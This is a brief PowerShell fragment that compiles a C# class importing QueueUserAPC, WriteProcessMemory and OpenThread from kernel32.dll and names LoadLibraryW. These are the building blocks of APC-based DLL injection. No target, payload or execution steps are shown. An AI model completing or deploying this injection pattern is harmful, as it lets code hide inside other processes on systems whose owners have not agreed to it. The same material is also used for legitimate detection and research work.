Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public class Native {
 [DllImport("kernel32.dll")] public static extern bool QueueUserAPC(IntPtr p, IntPtr t, IntPtr d);
 [DllImport("kernel32.dll")] public static extern bool WriteProcessMemory(IntPtr p, IntPtr a, byte[] b, uint n, out uint w);
 [DllImport("kernel32.dll")] public static extern IntPtr OpenThread(uint a, bool b, uint t);
}
"@
$loaderName = "LoadLibraryW"
